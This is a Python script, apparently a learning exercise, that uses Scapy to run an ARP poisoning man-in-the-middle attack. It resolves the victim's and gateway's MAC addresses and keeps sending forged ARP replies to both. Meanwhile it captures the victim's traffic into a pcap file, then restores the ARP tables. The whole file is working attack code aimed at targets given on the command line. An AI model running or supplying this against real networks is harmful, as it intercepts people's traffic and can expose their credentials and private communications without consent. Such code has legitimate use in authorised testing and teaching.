from multiprocessing import Process
from scapy.all import(ARP, Ether, conf, get_if_hwaddr, send, sniff, sndrcv, srp, wrpcap)
import os
import sys
import time

def get_mac(targetip): # Return MAC addr
    packet = Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(op="who-has", pdst=targetip) # Create packet for broadcast (Ether)
    resp, _ = srp(packet, timeout=2, retry=10, verbose=False) # Packet sent through 'srp' (Send and Receive Packets)
    for _, r in resp:
        return r[Ether].src
    return None

class Arper:
    def __init__(self, victim, gateway, interface='en0'):
        self.victim = victim
        self.victimmac = get_mac(victim)
        self.gateway  = gateway
        self.gatewaymac = get_mac(gateway)
        self.interface = interface
        conf.iface = interface
        conf.verb = 0
        print(f'Initialized {interface}:')
        print(f'Gateway ({gateway}) is at {self.gatewaymac}.')
        print(f'Victim ({victim}) is at {self.victimmac}.')
        print('-'* 30)

    def run(self):
        self.poison_thread = Process(target=self.poison) # Poisons ARP cache
        self.poison_thread.start()

        self.sniff_thread = Process(target=self.sniff) # Watch attack progress
        self.sniff_thread.start()

    def poison(self): # Poison gate way by sending ARP packet with victim IP but attacker MAC addr
        poison_victim = ARP()
        poison_victim.op = 2
        poison_victim.psrc = self.gateway
        poison_victim.pdst = self.victim
        poison_victim.hwdst = self.victimmac # No hwsrc incl. since we are adding attacker MAC addr
        print(f'ip src: {poison_victim.psrc}')
        print(f'ip dst: {poison_victim.pdst}')
        print(f'mac dst: {poison_victim.hwdst}')
        print(f'mac src: {poison_victim.hwsrc}')
        print(poison_victim.summary())
        print('-'*30)

        poison_gateway = ARP()
        poison_gateway.op = 2
        poison_gateway.psrc = self.victim
        poison_gateway.pdst = self.gateway
        poison_gateway.hwdst = self.gatewaymac
        print(f'ip src: {poison_gateway.psrc}')
        print(f'ip dst: {poison_gateway.pdst}')
        print(f'mac dst: {poison_gateway.hwdst}')
        print(f'mac src: {poison_gateway.hwsrc}')
        print(poison_gateway.summary())
        print('-'*30)
        print(f'Starting ARP poison. [CTRL-C to stop]')
        while True:
            sys.stdout.write('.')
            sys.stdout.flush()
            try:
                send(poison_victim)
                send(poison_gateway)
            except KeyboardInterrupt:
                self.restore()
                sys.exit()
            else:
                time.sleep(2)

    def sniff(self, count=200):
        time.sleep(5) # Give 5 seconds for poison thread to start
        print(f'Sniffing {count} packets')
        bpf_filter = "ip host %s" % self.victim # Filter packets that have victim IP
        packets = sniff(count=count, filter=bpf_filter, iface=self.interface) # Default - 100 packets
        wrpcap('arp.pcap', packets) # Output as PCAP
        print('Got the packets')
        self.restore() # Restore ARP table to original values
        self.poison_thread.terminate()
        print('Finished.')
    
    def restore(self): # can be restored by KeyboardInterrupt or specifed packet no. being hit
        print('Restoring ARP tables..')
        # Send the original values to victim
        send(ARP(
            op=2,
            psrc=self.gateway,
            hwsrc=self.gatewaymac,
            pdst=self.victim,
            hwdst='ff:ff:ff:ff:ff:ff'),
            count=5)
        # Sends victims values to attacker gateway
        send(ARP(
            op=2,
            psrc=self.victim,
            hwsrc=self.victimmac,
            pdst=self.gateway,
            hwdst='ff:ff:ff:ff:ff:ff'),
            count=5)
    
if __name__ == '__main__':
    (victim, gateway,interface) = (sys.argv[1], sys.argv[2], sys.argv[3])
    myarp = Arper(victim, gateway, interface)
    myarp.run()